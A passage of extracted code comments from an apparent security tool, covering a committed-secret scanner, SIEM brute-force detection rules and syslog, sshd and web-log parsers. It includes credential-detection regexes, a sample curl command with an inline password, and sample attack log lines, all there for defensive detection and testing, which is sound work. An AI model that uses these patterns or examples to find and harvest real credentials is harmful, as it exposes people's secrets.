//   matches sk-ant- too. Whichever entry ran first claimed the key, and
```

**Line 119** 

```
//   OpenAI ran first - so an Anthropic credential was reported as an
```

**Line 120** 

```
//   OpenAI one.
```

**Line 121** 

```
//
```

**Line 122** 

```
//   That is not a cosmetic mislabel. The remediation tells the reader
```

**Line 123** 

```
//   which provider to revoke at, so the finding sent them to the wrong
```

**Line 124** 

```
//   console while their real key stayed live. A confident, specific,
```

**Line 125** 

```
//   wrong instruction is worse than a vague one.
```

**Line 126** 

```
//
```

**Line 127** 

```
//   Found by probing the detectors against each other rather than by any
```

**Line 128** 

```
//   single-vendor test, which is why the ordering test below exists.
```

**Line 135** 

```
// DELIBERATELY ABSENT: the Twilio account SID, /AC[0-9a-fA-F]{32}/.
```

**Line 136** 

```
//   Two reasons, and the second is the disqualifying one.
```

**Line 137** 

```
//
```

**Line 138** 

```
//   It is not a credential. The SID identifies an account the way a
```

**Line 139** 

```
//   username does; the auth token beside it is the secret. Reporting an
```

**Line 140** 

```
//   identifier as a leaked credential is a Critical finding about nothing.
```

**Line 141** 

```
//
```

**Line 142** 

```
//   And the pattern is indistinguishable from ordinary uppercase hex, so
```

**Line 143** 

```
//   any 34-character checksum in a config file matched it. A probe with
```

**Line 144** 

```
//   "ACBD18DB4CC2F85CEDEF654FCCC4A4D8AA" was reported as a leaked Twilio
```

**Line 145** 

```
//   credential. A rule that cannot tell a checksum from a secret does not
```

**Line 146** 

```
//   belong in the tier whose entire claim is certainty.
```

**Line 148** 

```
// A private key header. The most serious single line in this file: it is
```

**Line 149** 

```
// not a credential that can be rotated quietly, it is an identity.
```

**Line 156** 

```
// A connection string with the password inline. CWE-259 is the more
```

**Line 157** 

```
// specific "Use of Hard-coded Password".
```

**Line 164** 

```
// Sentinel's own service tokens (migration 140). A security tool that
```

**Line 165** 

```
// leaks its own credential and does not notice would be a poor
```

**Line 166** 

```
// advertisement.
```

**Line 170** (kept in code)

```
/**
 * Names that mean the value beside them is meant to be secret.
 *
 * The entropy tier fires only when a high-entropy string is ASSIGNED to one
 * of these. Entropy alone is not evidence of anything - a git SHA has plenty
 * and is not a secret - so the variable name is doing the real work, and the
 * entropy only rules out `password = "changeme"`.
 */
```

**Line 178** (kept in code)

```
/**
 *  RESUME(secret-in-argv) KNOWN
 *    A credential passed as a command argument is missed:
 *
 *        curl -u "archive:Wm4Kp9Rt2Nx7Vb3Zq6Hf1Lc" https://...
 *
 *    Both tiers need an anchor this has none of - no issuer prefix, and no
 *    assignment to a secret-sounding name for the entropy tier to hang on.
 *    eval/corpus/backup-cron.sh is labelled and LEFT FAILING on purpose, so
 *    recall reads 97.3% rather than 100%.
 *
 *    Fixing it means a third rule shape matching user:password inside an
 *    argument. Do that against the 43 clean cases: the risk is flagging
 *    every host:port pair and every "make: entry" in a log line, and the
 *    clean half of the corpus is what will tell you.
 */
```

**Line 197** 

```
/**
 * Split a variable name into words before matching it.
 *
 * WHY THIS EXISTS, AND IT IS THE MOST EMBARRASSING GAP THE CORPUS FOUND.
 *   SECRET_NAME anchors on \b, and an underscore is a word character. So
 *   `DB_PASSWORD` had NO word boundary before `PASSWORD` and did not match -
 *   nor did `APP_SECRET`, `refreshToken`, or `clientSecret`.
 *
 *   That is not an exotic edge case. `DB_PASSWORD` is close to the single
 *   most common name a committed credential is given, and the entropy tier
 *   was blind to every prefixed and camelCased variant of every name in the
 *   list. The rule read as though it covered them.
 *
 *   Found by growing the evaluation corpus to 100 cases, not by review: the
 *   original 25 happened to use bare names like `clientSecret` and
 *   `$apiKey`, so nothing ever exercised a prefix.
 */
```

**Line 221** 

```
/**
 * An assignment of a quoted literal to a secret-sounding name.
 *
 * The optional quotes around the NAME are what let this see JSON and YAML.
 * Without them `"ClientSecret": "..."` did not match, because the pattern
 * demanded a bare identifier before the colon - so an entire class of file
 * where credentials habitually live was invisible to the entropy tier.
 */
```

**Line 232** 

```
/**
 * Strings that look like secrets and are not.
 *
 * Every entry here was chosen because flagging it makes the tool worse. A
 * scanner people mute has a recall of zero regardless of what it detects.
 */
```

**Line 239** 

```
// The universal way of saying "put your key here". Flagging an example
```

**Line 240** 

```
// means flagging every README and .env.example in existence.
```

**Line 245** 

```
// Template interpolation. `${process.env.API_KEY}` is the CORRECT pattern:
```

**Line 246** 

```
// flagging it would penalise exactly the fix the tool recommends.
```

**Line 254** 

```
// Hex digests and UUIDs: high entropy, structurally identifiable, not
```

**Line 255** 

```
// credentials. Lockfile integrity hashes are the biggest single source of
```

**Line 256** 

```
// entropy false positives in a JavaScript repository.
```

**Line 263** 

```
// Data URIs and import paths: long, not secret.
```

**Line 267** 

```
// A CONNECTION STRING OUT OF A README.
```

**Line 268** 

```
//   Found by the evaluation, not by reading the code. SETUP.md contains
```

**Line 269** 

```
//
```

**Line 270** 

```
//       DATABASE_URL=postgres://user:password@localhost:5432/dev
```

**Line 271** 

```
//
```

**Line 272** 

```
//   and it was reported as a leaked credential at Critical. Every getting
```

**Line 273** 

```
//   started guide ever written contains a line like that, so this single
```

**Line 274** 

```
//   rule would have fired on documentation in most repositories the tool
```

**Line 275** 

```
//   was ever pointed at - which is exactly how a scanner gets muted.
```

**Line 276** 

```
//
```

**Line 277** 

```
//   The tell is that the credentials are the words for credentials. A real
```

**Line 278** 

```
//   password is not the string "password", and a production host is not
```

**Line 279** 

```
//   localhost. Matching on that keeps the rule useful against db.py, whose
```

**Line 280** 

```
//   DSN carries a genuine-looking password against an internal hostname.
```

**Line 285** 

```
/**
 * A plain URL is not a secret, but a URL CAN BE one.
 *
 * Slack, Discord and Teams webhooks are bearer credentials that happen to be
 * shaped like links: anyone holding one can post as that integration, with
 * no other authentication. A blanket "ignore anything starting with https"
 * swallows them.
 *
 * That blanket rule used to sit in IGNORE above, and the evaluation scored
 * the Slack webhook case as a miss because of it - the issuer pattern
 * matched and the ignore list then threw the match away. Two rules that are
 * each individually reasonable, combining into a silent gap.
 */
```

**Line 302** 

```
//i.test(value) && !URL_IS_A_CREDENTIAL.test(value);
```

**Line 305** 

```
/**
 * Shannon entropy in bits per character.
 *
 * A measure of unpredictability. English prose sits near 3.5 to 4, a random
 * base64 string near 5.5 to 6. The threshold below is set at 4.0, which
 * separates "sentence" from "random" while accepting that the middle is
 * genuinely ambiguous - which is exactly why this tier reports 'probable'
 * rather than 'certain'.
 */
```

**Line 333** 

```
/** Which 1-based line an index falls on. */
```

**Line 342** 

```
/**
 * Show enough of a secret to find it, and not enough to use it.
 *
 * A report is read on screens, pasted into tickets, and stored in a database
 * that is backed up. Quoting a live credential in full copies it into every
 * one of those. Four leading characters identify which key it is; the rest
 * is redacted, and the length is kept because it helps confirm the format.
 */
```

**Line 356** 

```
/** Shown in the finding so a person knows which file to open. */
```

**Line 358** 

```
/** Safety valve for a pathological input. */
```

**Line 362** 

```
/**
 * Scan text for committed credentials.
 *
 * Returns ordinary Finding objects, so everything downstream - the
 * fingerprint, the identity upsert, the triage queue, the report - handles
 * them exactly like a model finding, distinguished only by `detector` and
 * `confidence`.
 */
```

**Line 377** 

```
// Deduplicate on the secret itself. The same key pasted into four files in
```

**Line 378** 

```
// one payload is one leaked credential to rotate, not four.
```

**Line 381** 

```
// --- Tier 1: published issuer formats. Certain. --------------------------
```

**Line 383** 

```
// Fresh RegExp per scan: a /g regex carries lastIndex between calls, so a
```

**Line 384** 

```
// shared instance would start mid-string on the second file and silently
```

**Line 385** 

```
// skip matches. A classic and completely invisible bug.
```

**Line 405** 

```
// A documented issuer prefix. Nothing was judged.
```

**Line 416** 

```
// --- Tier 2: high entropy against a secret-sounding name. Probable. ------
```

**Line 426** 

```
// Already reported by tier 1, with certainty. Reporting it again at a
```

**Line 427** 

```
// lower confidence would make the same credential appear twice at two
```

**Line 428** 

```
// different severities.
```

**Line 444** 

```
// The name suggests it and the entropy is consistent with it. Neither
```

**Line 445** 

```
// proves it. A person decides, and the severity says so.
```

## src/server/03-ingest/detect.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.26  DETECTION - turning a stream of events into a short list of alerts
 * ===========================================================================
 *
 *  WHERE THIS SITS
 *    Ingestion (3.20-3.25) answers "what happened", one event at a time. This
 *    answers the question a SIEM exists for: "which of those, taken together,
 *    is worth waking somebody for?" A single failed SSH login is noise; a
 *    hundred from one address in a minute is a brute-force attempt. The
 *    difference is correlation, and correlation is this file.
 *
 *  TWO RULE SHAPES, AND WHY ONLY TWO TO START
 *    single      one event is enough: root logging in directly, a known-bad
 *                token seen. A field match, nothing more.
 *    threshold   N events matching a filter, grouped by a field (a source IP,
 *                an account), inside a time window. This is the shape that
 *                catches brute force and scanning, and it is the 80% of real
 *                detections. Sequence rules ("A then B within T") are a later
 *                step, not built here.
 *
 *  STANDARDS, NOT INVENTION
 *    Every rule carries a MITRE ATT&CK technique id, so a detection maps onto
 *    the same public catalogue every other tool uses - the same reason events
 *    are OCSF-shaped and vulnerabilities come from OSV. The rule model here is
 *    deliberately Sigma-shaped (a filter plus a condition) so a real Sigma YAML
 *    importer can map onto it later without reshaping anything.
 *
 *  PURE CORE, THIN DATABASE EDGE
 *    runDetections is a pure function of (events, rules): no clock, no network,
 *    no database, so the correlation logic is tested against events written
 *    down in a test rather than against whatever a live box happens to emit.
 *    detectFromDatabase is the only part that touches Postgres, and it does
 *    nothing but fetch a window of events and hand them to the pure core.
 *
 *  MEASURED AGAINST A CORPUS
 *    A detection rule has a precision and a recall like any detector, and these
 *    are now measured, not assumed. eval/detect-corpus.json is a labelled event
 *    corpus - 12 cases, 6 firing and the rest clean, every expected detection
 *    anchored to a MITRE ATT&CK technique - and src/eval/detect-corpus.ts feeds
 *    it through the real runDetections and scores it, the same shape as the host
 *    corpus (EVAL 3). On that corpus the rules score precision 1.00 and recall
 *    1.00, Wilson lower bound 0.61 - modest because the corpus is small, which
 *    is the honest floor, not a disappointment; grow the corpus to tighten it.
 *    The clean cases (four failures, five spread beyond the window, two
 *    addresses each under the threshold) are the half that proves these are
 *    detectors and not tripwires. The corpus test is the regression guard.
 *
 *  EDIT THIS FILE WHEN
 *    - a detection rule is added (add it to RULES, give it an ATT&CK id), or
 *      the rule model grows a new shape.
 */
```

**Line 55** 

```
/** The fields a rule may match on. All optional; all must hold to match. */
```

**Line 61** 

```
/** Case-insensitive substring of the message. */
```

**Line 65** 

```
/**
 * One detection rule. A single interface rather than a discriminated union,
 * because this project compiles without strictNullChecks and a union does not
 * narrow on `kind` without it (see 3.20). `kind` says which fields are read;
 * the threshold fields are present exactly when kind is "threshold".
 */
```

**Line 74** 

```
/** Sentinel severity, 0 CRITICAL .. 4 INFO, the same scale findings use. */
```

**Line 76** 

```
/** MITRE ATT&CK technique, e.g. "T1110". */
```

**Line 80** 

```
/** threshold: the field whose value groups events, e.g. "srcIp". */
```

**Line 82** 

```
/** threshold: fire when a group reaches this many events in the window. */
```

**Line 84** 

```
/** threshold: the sliding window, in minutes. */
```

**Line 88** 

```
/** One event, normalised for detection. The DB edge maps rows to this. */
```

**Line 106** 

```
/** The grouped value that triggered a threshold rule (an IP, an account). */
```

**Line 108** 

```
/** How many events made up the detection. */
```

**Line 112** 

```
/** public_refs of the triggering events, capped so one flood is not endless. */
```

**Line 117** 

```
/**
 * The starter rule set. Small and defended, not a dump of a community pack:
 * each one is a shape the ingest parsers actually produce, and each cites the
 * technique it detects.
 */
```

**Line 155** 

```
/** Cap on how many event refs a single detection carries. */
```

**Line 158** 

```
/** Does one event satisfy a match? Every provided field must hold. */
```

**Line 176** 

```
/**
 * The widest run of events, all within `windowMs` of the first, from a list
 * sorted by time. Classic two-pointer sliding window: it answers "did this
 * group ever reach N events inside the window", which is exactly a threshold
 * rule. Returns the peak run, or null if the group never met the count.
 */
```

**Line 211** 

```
/**
 * The pure core. Evaluate every rule over the events and return the detections,
 * worst (lowest severity number) first. No clock, no I/O.
 */
```

**Line 223** 

```
// One detection per matching event: a single-event rule is its own alert.
```

**Line 228** 

```
// threshold: group, then find the peak window per group.
```

**Line 236** 

```
// cannot group an event with no such field
```

**Line 249** 

```
// Worst first: lower severity number is more severe, then more events.
```

**Line 253** 

```
/**
 * The database edge. Fetch a window of recent events and run the rules over
 * them. In memory over a bounded window on purpose: at SIEM scale this pushes
 * into SQL, but a bounded recent window is the honest first step and keeps the
 * correlation logic in one tested place.
 */
```

**Line 287** 

```
// pg returns a Date for timestamptz by default, an ISO string when the
```

**Line 288** 

```
// type parser is off; new Date accepts either, so normalise unconditionally.
```

## src/server/03-ingest/event.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.20  EVENT INGESTION - a raw log line becomes a canonical row
 * ===========================================================================
 *
 *  WHERE THIS SITS
 *    This is the bridge the escalation review (docs/SIEM-ESCALATION.md) called
 *    the single most important step: without events flowing in continuously,
 *    nothing else in a SIEM is possible. The audit pipeline answers "is this
 *    code safe"; this answers "what is happening", one event at a time, from
 *    any source.
 *
 *  WHAT NORMALISATION MEANS, AND WHY IT IS THE HARD PART
 *    Fifty sources have fifty shapes. The value of a SIEM is asking one
 *    question across all of them, which is only possible if they are first
 *    reshaped into one row. A parser's whole job is to say, for a given
 *    source, which of its fields is the actor, which is the target, when it
 *    happened, and how it turned out - and to keep everything else verbatim
 *    in `raw` so nothing is lost and a better parser can backfill later.
 *
 *    The canonical shape is OCSF's (migration 210), not one invented here.
 *
 *  VALIDATION IS FAIL-CLOSED PER EVENT, NOT PER BATCH
 *    A shipper sends a hundred events and three are malformed. Rejecting the
 *    batch loses the ninety-seven good ones; accepting the three unshaped
 *    poisons every query that assumes the schema. So each event is validated
 *    on its own: the good ones are stored, the bad ones are counted and
 *    reported back with the reason, and the caller learns exactly what to
 *    fix. That is the same "a check that did not run is not a check that
 *    passed" discipline the rest of the codebase follows - here it is "an
 *    event that did not parse is not an event that was clean".
 *
 *  EDIT THIS FILE WHEN
 *    - a new source parser is added (a function raw -> CanonicalEvent)
 *    - the canonical shape changes (that is migration 210 first, then here)
 */
```

**Line 40** 

```
/** The OCSF classes migration 210 accepts. Kept in step with ck_event_class. */
```

**Line 52** 

```
/**
 * One event, already normalised, ready to store.
 *
 * The five-step severity is the same scale weakness ranks on (0 CRITICAL to
 * 4 INFO), so an event and a finding can share one ordering. It defaults to
 * INFO because most log lines are not incidents, and a source that means
 * something worse has to say so.
 */
```

**Line 84** 

```
/** public_refs of stored events, in order, for a caller that wants them. */
```

**Line 88** 

```
/** An IPv4/IPv6 shape check good enough to keep junk out of an inet column. */
```

**Line 90** 

```
// inet in Postgres is strict; a bad value would abort the insert. This is
```

**Line 91** 

```
// the cheap pre-check so one malformed address rejects its own event
```

**Line 92** 

```
// rather than the transaction.
```

**Line 99** 

```
/**
 * The result of checking one event: either a value or a reason it was refused.
 *
 * A single interface with two optional fields rather than a discriminated
 * union, because this project compiles without strictNullChecks (see
 * tsconfig) and a `{ok:true}|{ok:false}` union does not narrow on the `ok`
 * discriminant without it. `ok` still says which field is populated; the type
 * simply does not prove it for you here. `value` is present exactly when `ok`.
 */
```

**Line 114** 

```
/**
 * Check one event and turn it into canonical values, or say why not.
 *
 * Pure and synchronous on purpose: validation must not touch the network or
 * the clock in a way a test cannot control, and a batch of a thousand should
 * not open a thousand async boundaries.
 */
```

**Line 129** 

```
// THE VALIDATOR MUST REFUSE EVERYTHING THE DATABASE REFUSES, or the
```

**Line 130** 

```
// per-event promise is a lie. ck_event_not_future (migration 210) aborts
```

**Line 131** 

```
// the whole insert transaction on a single future timestamp, which would
```

**Line 132** 

```
// take every good event in the batch down with the one bad one. Found by
```

**Line 133** 

```
// running a mixed batch against a real database: the constraint fired
```

**Line 134** 

```
// inside the transaction instead of the event rejecting itself here. Ten
```

**Line 135** 

```
// minutes of tolerance matches the constraint's own clock-skew allowance.
```

**Line 202** 

```
/**
 * Store a batch. Good events land, bad events are reported, one transaction.
 *
 * WHY ONE TRANSACTION FOR THE GOOD ONES
 *   A shipper retries a failed batch. If half committed and half did not, the
 *   retry duplicates the half that did. Committing the accepted events
 *   together means a batch either lands or does not, so a retry is safe: it
 *   either all happened or none did. The rejected ones never enter, so they
 *   are not part of that question.
 */
```

## src/server/03-ingest/parsers/index.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.24  THE PARSER DISPATCHER - a raw line becomes a canonical event
 * ===========================================================================
 *
 *  WHAT THIS COMPOSES
 *    Ingestion is two questions asked in order. The envelope parser (3.21)
 *    answers "when, which host, which program, at what severity". The content
 *    parsers (3.22 sshd, 3.23 web) answer "what happened, to whom, by whom,
 *    with what outcome". This file joins them: it reads the envelope, routes
 *    the content to the parser that understands the program, and merges the
 *    two into the one canonical shape event.ts and migration 210 agree on.
 *
 *  HOW ROUTING WORKS, AND WHY IT DEGRADES INSTEAD OF DROPPING
 *    The syslog tag ("sshd", "nginx") picks the parser. A caller that already
 *    knows the source can also name it. If no parser matches, or the matched
 *    parser returns null because the specific wording was not modelled, the
 *    line still becomes an event - a generic application log carrying the
 *    envelope's severity and the full text as the message. A partly understood
 *    log is kept; nothing a shipper sends is silently dropped here. That is the
 *    same discipline event.ts states: an event that did not parse is not an
 *    event that was clean, but it is still an event.
 *
 *  WHAT IT RETURNS
 *    A plain object in CanonicalEvent shape, deliberately NOT pre-validated:
 *    it flows into ingestEvents, which validates every event the same way
 *    whether it came from a parser or straight off the HTTP endpoint. One
 *    gate, not two.
 *
 *  EDIT THIS FILE WHEN
 *    - a new content parser is added (import it and add a row to PARSERS)
 */
```

**Line 38** 

```
/**
 * What a content parser extracts from the message body. Everything the
 * envelope already knows (time, host, severity) is filled in by the
 * dispatcher, so a content parser only says what the words mean.
 */
```

**Line 51** 

```
/** Overrides the envelope severity when the content is more specific. */
```

**Line 62** 

```
/**
 * Program name to parser. The key is matched against the syslog tag and
 * against an explicit sourceType a caller may pass. sshd covers auth.log;
 * nginx and apache both write the combined access format weblog reads.
 */
```

**Line 77** 

```
/** The sourceType stamped on an event, so a query can filter by kind of log. */
```

**Line 84** 

```
/**
 * Turn one raw log line into a canonical-event object ready for ingestEvents.
 *
 * `sourceName` is who sent it - a shipper's host label, used when the line
 * itself names no host. `hint` lets a caller that already knows the source
 * (a file tailer reading /var/log/auth.log) route directly instead of relying
 * on the tag.
 */
```

**Line 99** 

```
// Choose a parser: an explicit hint first, then the syslog tag.
```

**Line 109** 

```
// severity comes from the content when it is specific, else the envelope.
```

**Line 129** 

```
// No parser, or a parser that did not recognise the wording. Keep the line
```

**Line 130** 

```
// as a generic application event so it is searchable and not lost.
```

## src/server/03-ingest/parsers/sshd.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.22  SSHD / auth.log - the line a brute-force attack is made of
 * ===========================================================================
 *
 *  WHY SSH AUTH IS THE FIRST CONTENT PARSER
 *    The syslog parser (3.21) gives us the envelope: when, which host, which
 *    program. It does not know what "Failed password for root from 1.2.3.4"
 *    means. This does. SSH authentication is where an internet-facing box is
 *    attacked most, and a single failed login is nothing while a thousand from
 *    one address in a minute is the whole story - so the field this pulls out
 *    that matters most is the source IP, because correlation across lines is
 *    what turns noise into a detection later.
 *
 *  WHAT IT READS
 *    The lines OpenSSH actually writes to auth.log, in their real wording:
 *      Failed password for root from 203.0.113.7 port 22 ssh2
 *      Failed password for invalid user admin from 203.0.113.7 port 40222 ssh2
 *      Accepted password for deploy from 10.0.0.5 port 54321 ssh2
 *      Accepted publickey for deploy from 10.0.0.5 port 54321 ssh2: RSA SHA256:...
 *      Invalid user admin from 203.0.113.7 port 40222
 *      Connection closed by authenticating user root 203.0.113.7 port 40222 [preauth]
 *      pam_unix(sshd:auth): authentication failure; ... rhost=203.0.113.7 user=root
 *
 *  WHAT IT RETURNS, AND THE ONE RULE
 *    A ParsedContent, or null. null means "this is an sshd line I do not
 *    recognise" - the dispatcher then keeps it as a generic event rather than
 *    inventing an actor or an outcome the line did not state. Guessing an
 *    actor is worse than admitting the line was only partly understood.
 *
 *  EDIT THIS FILE WHEN
 *    - a new OpenSSH message wording needs an actor/outcome (add a branch)
 */
```

**Line 36** 

```
/** authentication severity: a rejected attempt is MEDIUM, a success is INFO. */
```

**Line 43** 

```
// Accepted password | publickey for <user> from <ip> ...
```

**Line 61** 

```
// Failed password for [invalid user] <user> from <ip> ...
```

**Line 79** 

```
// Invalid user <user> from <ip> [port N] - a probe for an account name.
```

**Line 94** 

```
// pam_unix(...): authentication failure; ... rhost=<ip> user=<user>
```

**Line 110** 

```
// Connection closed / Disconnected ... from <ip> [preauth] - a scan that
```

**Line 111** 

```
// hung up before authenticating. An IP with no user, still worth keeping
```

**Line 112** 

```
// because it is the same address that shows up in the failures above.
```

**Line 128** 

```
// An sshd line this parser does not model. Let the dispatcher keep it whole.
```

## src/server/03-ingest/parsers/syslog.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.21  SYSLOG - the envelope every device and daemon speaks
 * ===========================================================================
 *
 *  WHAT SYSLOG IS, AND WHY IT IS THE FIRST TRANSPORT
 *    Syslog is the oldest and most universal logging format: routers,
 *    firewalls, switches, and every Unix daemon can emit it, usually with no
 *    agent to install. A SIEM that speaks syslog can ingest from hardware
 *    that will never run a shipper. That is why the escalation review
 *    (docs/SIEM-ESCALATION.md, Domain 1) lists a syslog receiver first among
 *    the data sources, and why this parser exists before any other.
 *
 *  TWO FORMATS, BOTH REAL
 *    RFC 3164 (BSD syslog, 1980s, still everywhere):
 *      <PRI>Mmm dd hh:mm:ss HOST TAG: message
 *    RFC 5424 (2009, structured):
 *      <PRI>1 ISO8601 HOST APP PROCID MSGID [SD] message
 *
 *    A receiver on a real network sees both, so this reads both, and falls
 *    back to treating an unrecognised line as a bare message rather than
 *    dropping it - a log you could not fully parse is still a log you must
 *    not lose.
 *
 *  THE PRI, AND THE SEVERITY MAP
 *    <PRI> encodes facility * 8 + severity. The severity is syslog's own
 *    0..7 scale, which this maps onto Sentinel's 0..4 (CRITICAL..INFO) so a
 *    syslog event ranks on the same scale as a finding. The mapping is stated
 *    in severityFromSyslog below rather than guessed at a call site.
 *
 *  THE 3164 YEAR PROBLEM, NAMED RATHER THAN HIDDEN
 *    RFC 3164 timestamps carry no year. The only honest options are "assume
 *    the current year" or "refuse the line", and refusing loses real logs
 *    over a format decision made in the 1980s. So the current year is
 *    assumed, and a line whose month is in the future is nudged to last year
 *    (a December log read in January). It is a heuristic, and it is the
 *    reason 5424, which has a real timestamp, is preferred when present.
 *
 *  THE 3164 TIMEZONE PROBLEM, AND WHY A FUTURE 3164 TIME BECOMES NOW
 *    A 3164 timestamp also carries no timezone: it is the SENDER's wall clock,
 *    read here as this host's local time. When the sender is in a zone ahead
 *    of us, or its clock is skewed, a log from a minute ago parses as minutes
 *    or hours in the future - and the ingest validator (3.20) rejects any
 *    future timestamp, so a legitimate recent log would be dropped. A zoneless
 *    time cannot be trusted to be genuinely future, so a 3164 time that lands
 *    beyond the same skew window the validator uses is treated as timezone or
 *    skew and replaced with the receipt time (now). The event is kept with an
 *    honest "when we saw it" rather than dropped over an offset we cannot know.
 *    5424 has a real timezone, so a future 5424 time is a real clock fault and
 *    is left to the validator to refuse.
 *
 *  EDIT THIS FILE WHEN
 *    - a device emits a dialect neither RFC quite covers (add a branch, keep
 *      the bare-message fallback as the floor)
 */
```

**Line 58** 

```
/** Sentinel severity, 0 CRITICAL .. 4 INFO, mapped from the syslog PRI. */
```

**Line 60** 

```
/** When the device says it happened, as an ISO string. */
```

**Line 62** 

```
/** The host the device named itself, if it did. */
```

**Line 64** 

```
/** The program: "sshd", "nginx", "kernel". Used to route the content. */
```

**Line 66** 

```
/** Everything after the envelope - the actual log line to parse further. */
```

**Line 70** 

```
/**
 * Syslog severity 0..7 to Sentinel severity 0..4.
 *
 *   syslog 0 emerg / 1 alert / 2 crit  -> 0 CRITICAL
 *   syslog 3 err                       -> 1 HIGH
 *   syslog 4 warning                   -> 2 MEDIUM
 *   syslog 5 notice                    -> 3 LOW
 *   syslog 6 info / 7 debug            -> 4 INFO
 */
```

**Line 87** 

```
/** Assume the current year for a 3164 timestamp, correcting a December/January
 *  wrap so a log from last month does not land a year in the future. */
```

**Line 92** 

```
// If the parsed month is more than one month ahead of now, it is last year's.
```

**Line 102** 

```
/** The clock-skew window the ingest validator (3.20) allows on a future
 *  timestamp. A zoneless 3164 time past it is timezone or skew, not a real
 *  future event, so it is replaced with the receipt time. Kept in step with
 *  validateEvent's own 10-minute allowance. */
```

**Line 108** 

```
/** Resolve a zoneless 3164 wall-clock stamp to an ISO string, never a future
 *  one: an unparseable or future-looking time becomes now (receipt time). */
```

**Line 117** 

```
/**
 * Parse one syslog line into its envelope. Never throws, never returns null:
 * an unparseable line becomes a bare INFO message with the raw text, because
 * losing it is worse than shaping it poorly.
 */
```

**Line 128** 

```
// <PRI> if present. facility*8 + severity.
```

**Line 135** 

```
// RFC 5424: a version digit, then an ISO timestamp.
```

**Line 153** 

```
// RFC 3164: "Mmm dd hh:mm:ss HOST TAG: message"
```

**Line 171** 

```
// Neither shape. Keep the whole line as the message so nothing is lost.
```

## src/server/03-ingest/parsers/weblog.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.23  WEB ACCESS LOG - nginx and apache, the combined format
 * ===========================================================================
 *
 *  WHY A WEB LOG IS THE SECOND CONTENT PARSER
 *    After SSH, the most-attacked surface a small deployment has is its own
 *    web server. The access log is where a path-traversal probe, an admin-panel
 *    sweep, or a burst of 401s shows up first - the same "one line is nothing,
 *    a pattern is everything" shape as SSH, which is why they share a severity
 *    idea: a 200 is INFO, a 4xx/5xx is worth ranking above it.
 *
 *  THE FORMAT
 *    Both nginx's default and apache's "combined" write the same fields:
 *      %h %l %u %t "%r" %>s %b "%{Referer}i" "%{User-Agent}i"
 *    which reads as:
 *      203.0.113.7 - alice [15/Sep/2026:10:00:00 +0000] "GET /admin HTTP/1.1" 401 12 "-" "curl/8.0"
 *    The referer and user-agent are optional here so a plainer log still parses.
 *
 *  WHAT IT PULLS OUT
 *    src IP (%h), the user if the server authenticated one (%u, "-" when not),
 *    the method and path from the request line, and the status code - which
 *    decides the outcome and the severity. The user agent goes into raw because
 *    it is often the tell in an attack but is not a first-class field.
 *
 *  EDIT THIS FILE WHEN
 *    - a server writes a materially different access format (add a branch;
 *      keep returning null when unsure so the line survives as a generic event)
 */
```

**Line 32** 

```
/** Status to Sentinel severity. A server error outranks a client error, and
 *  the auth codes outrank a plain not-found, because they are what a sweep
 *  looks like. A success is INFO. */
```

**Line 36** 

```
// MEDIUM: the server itself failed
```

**Line 37** 

```
// MEDIUM: refused access
```

**Line 38** 

```
// LOW: other client error, e.g. 404 probes
```

**Line 39** 

```
// INFO: a normal request
```

**Line 45** 

```
// %h %l %u [%t] "METHOD path proto" status bytes ["referer" "user-agent"]?
```

## src/server/03-ingest/syslog-server.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.25  SYSLOG RECEIVER - the listener a device ships to with no agent
 * ===========================================================================
 *
 *  WHAT IT IS
 *    A UDP and TCP listener that speaks syslog, so a router, firewall, or any
 *    Unix box can point its logs here with one line of its own config and no
 *    software installed on it. Each line is parsed (3.24), normalised, and
 *    stored through the same ingestEvents path the HTTP endpoint uses (3.20) -
 *    one gate, whether an event arrived over a socket or an API call.
 *
 *  OFF BY DEFAULT, AND WHY THAT IS NOT TIMIDITY
 *    Syslog the protocol has no authentication: anything that can reach the
 *    port can write events, and a flood of forged events is a denial-of-truth
 *    attack that buries a real incident. So the receiver only binds when
 *    SYSLOG_ENABLED=true is set deliberately, and the operator is expected to
 *    put it on a trusted network segment or behind a firewall - the same
 *    posture every real syslog collector takes. It also needs a database,
 *    because an event is a row; with none, it declines to bind rather than
 *    accept traffic it cannot keep.
 *
 *  WHY IT BATCHES INSTEAD OF STORING EACH LINE
 *    A busy host emits thousands of lines a second. One INSERT transaction per
 *    datagram would spend the database on overhead. Lines are buffered and
 *    flushed on a short timer, or immediately when the buffer is full, so a
 *    burst becomes a few transactions instead of thousands. The cost is up to
 *    one flush interval of delay before an event is queryable, which for a log
 *    pipeline is the right trade.
 *
 *  TCP FRAMING
 *    This reads newline-delimited lines, which is what the common senders
 *    (rsyslog's plain TCP, logger, netcat) write. RFC 6587 octet-counting is
 *    not handled; a sender that uses it should use UDP or the HTTP endpoint.
 *
 *  WHY THE MODULE HOLDS THE SOCKETS
 *    Like the queue (2.x), the sockets live in module state with start/stop
 *    functions, so shutdown.ts can close them in its drain the same way it
 *    stops the queue - without the entry point threading a handle through.
 *
 *  EDIT THIS FILE WHEN
 *    - the framing, batching, or bind configuration changes
 */
```

**Line 54** 

```
// 514 is the well-known port but needs root to bind. Default to an
```

**Line 55** 

```
// unprivileged port; an operator who wants 514 sets it and runs with the
```

**Line 56** 

```
// capability to bind it.
```

**Line 60** 

```
/** Flush when the buffer reaches this many lines, whatever the timer says. */
```

**Line 62** 

```
/** Flush at least this often, so a quiet source is not held indefinitely. */
```

**Line 76** 

```
/** Add one line to the buffer, flushing early if it is now full. */
```

**Line 83** 

```
/** Turn the buffered lines into events and store them in one batch. */
```

**Line 92** 

```
// A whole batch rejected from the socket means malformed traffic or a
```

**Line 93** 

```
// sender pointed at the wrong port. Worth a note; not worth stopping for.
```

**Line 109** 

```
/**
 * Bind the UDP and TCP listeners, if enabled and a database is present.
 * Returns true when it bound, false when it deliberately did not, so the
 * caller can log the reason without treating "off" as an error.
 */
```

**Line 123** 

```
// already running
```

**Line 126** 

```
// the flush timer must not keep the process alive on its own
```

**Line 128** 

```
// ---- UDP: one datagram is (usually) one message ----
```

**Line 135** 

```
// ---- TCP: a newline-delimited stream, buffered per connection ----
```

**Line 147** 

```
